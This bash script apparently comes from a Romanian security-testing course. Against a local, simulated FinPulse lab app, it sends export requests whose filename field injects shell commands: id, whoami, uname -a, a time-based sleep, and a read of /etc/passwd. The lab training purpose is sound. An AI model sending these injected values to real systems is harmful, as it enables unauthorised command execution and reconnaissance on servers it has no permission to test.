#!/usr/bin/env bash
# QualiAdept · Security Testing (OWASP) · Sesiunea 5 · OS command injection în export (shell SIMULAT)
# ⚖️ Rulează DOAR pe laboratorul local FinPulse. BASE implicit: http://localhost:3000
# Payload-uri de DETECȚIE, non-distructive (fără DROP/UPDATE/DELETE); shell-ul din /exports este SIMULAT de laborator.
set -u
BASE="${BASE:-http://localhost:3000}"
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
[ -f "$HERE/../_lib.sh" ] && source "$HERE/../_lib.sh"
type login >/dev/null 2>&1 || login() { curl -s -X POST "$BASE/api/v1/auth/login" -H 'Content-Type: application/json' \
  -d "{\"email\":\"$1\",\"password\":\"$2\"}" | sed -n 's/.*"token":"\([^"]*\)".*/\1/p'; }
step() { printf 'qa@finpulse-lab:~$ %s\n' "$1"; eval "$1"; printf '\n'; }
type lab_reset >/dev/null 2>&1 && lab_reset
cd "$HERE"

step 'TOKEN=$(login alice@alpha.finpulse.test '\''Alpha#2026'\'')'
step 'curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST "$BASE/api/v1/exports" -H "Authorization: Bearer $TOKEN" -H '\''Content-Type: application/json'\'' -d '\''{"format":"csv","filename":"report"}'\'''
step 'jq -r '\''.command // .file // .error, .output // .message // empty'\'' /tmp/fp.json'
step 'curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST "$BASE/api/v1/exports" -H "Authorization: Bearer $TOKEN" -H '\''Content-Type: application/json'\'' -d '\''{"format":"csv","filename":"report; id #"}'\'''
step 'jq -r '\''.command // .file // .error, .output // .message // empty'\'' /tmp/fp.json'
step 'curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST "$BASE/api/v1/exports" -H "Authorization: Bearer $TOKEN" -H '\''Content-Type: application/json'\'' -d '\''{"format":"csv","filename":"report$(whoami)"}'\'''
step 'jq -r '\''.command // .file // .error, .output // .message // empty'\'' /tmp/fp.json'
step 'curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST "$BASE/api/v1/exports" -H "Authorization: Bearer $TOKEN" -H '\''Content-Type: application/json'\'' -d '\''{"format":"csv","filename":"report | cat /etc/passwd #"}'\'''
step 'jq -r '\''.command // .file // .error, .output // .message // empty'\'' /tmp/fp.json'
step 'curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST "$BASE/api/v1/exports" -H "Authorization: Bearer $TOKEN" -H '\''Content-Type: application/json'\'' -d '\''{"format":"csv","filename":"report && uname -a #"}'\'''
step 'jq -r '\''.command // .file // .error, .output // .message // empty'\'' /tmp/fp.json'
step 'curl -s -o /tmp/fp.json -w "HTTP %{http_code} time=%{time_total}s\n" -X POST "$BASE/api/v1/exports" -H "Authorization: Bearer $TOKEN" -H '\''Content-Type: application/json'\'' -d '\''{"format":"csv","filename":"report; sleep 2 #"}'\'''
step 'jq -r '\''.command // .file // .error, .output // .message // empty'\'' /tmp/fp.json'
